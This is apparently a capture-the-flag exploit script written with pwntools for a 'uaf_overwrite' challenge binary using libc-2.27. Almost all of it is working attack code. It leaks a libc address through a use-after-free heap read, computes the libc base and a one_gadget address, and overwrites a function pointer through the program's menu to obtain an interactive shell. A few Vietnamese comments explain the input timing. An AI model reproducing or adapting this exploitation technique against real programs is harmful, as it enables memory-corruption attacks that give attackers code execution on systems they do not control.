#!/usr/bin/env python3
from pwn import *

exe = ELF('uaf_overwrite_patched', checksec=False)
libc = ELF('libc-2.27.so', checksec=False)
context.binary = exe

s= lambda data : p.send(data)
sa  = lambda msg, data: p.sendafter(msg, data)
sl  = lambda data: p.sendline(data)
sla = lambda msg, data: p.sendlineafter(msg, data)
sn  = lambda num: p.send(str(num).encode())
sna = lambda msg, num: p.sendafter(msg, str(num).encode())
sln = lambda num: p.sendline(str(num).encode())
slna = lambda msg, num: p.sendlineafter(msg, str(num).encode())

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
            b *main
            
        ''')

if args.REMOTE:
    p = remote('host', 1337)
else:
    p = process(exe.path)


GDB()

def human(weight,age) :
    sla(b'> ',b'1')
    sla(b'Weight: ',weight)
    sla(b'Age: ',str(age).encode())
def robot(weight):
    sla(b'> ',b'2')
    sla(b'Weight: ',weight)
def custom(size,data,idx) :
    sla(b'> ',b'3')
    sla(b'Size: ',size)
    sa(b'Data: ',data)
    sla(b'idx: ',idx)
### EXPLOIT ###
### LEAK LIBC ###
custom(str(0x500),b'AAAAA',b'10')
custom(str(0x500),b'BBBB',b'0')

sla(b'> ',b'3')
sla(b'Size: ',str(0x500))  
sa(b'Data: ',b'C')   #van de o day la sa da lay het phan b'Data: ' roi nen khong the su dung nhieu recvuntil(b'Data: ') duoc nua 
p.recvuntil(b'Data: ')
libc_leak = u64(p.recvline()[:-1].ljust(8, b'\x00')) # Ta phai lay duoc libc truoc khi nhap idx vi can ban no se in Data ra truoc  

sla(b'idx: ',b'10')
libc.address = libc_leak - 0x3ebc43
log.info(b'Leak libc: ' +hex(libc_leak).encode())
log.info(b'Leak base: ' +hex(libc.address).encode())
one_gadget = libc.address + 0x10a41c

info("One gadget: " + hex(one_gadget))
human("1",one_gadget)
robot("1")
p.interactive()
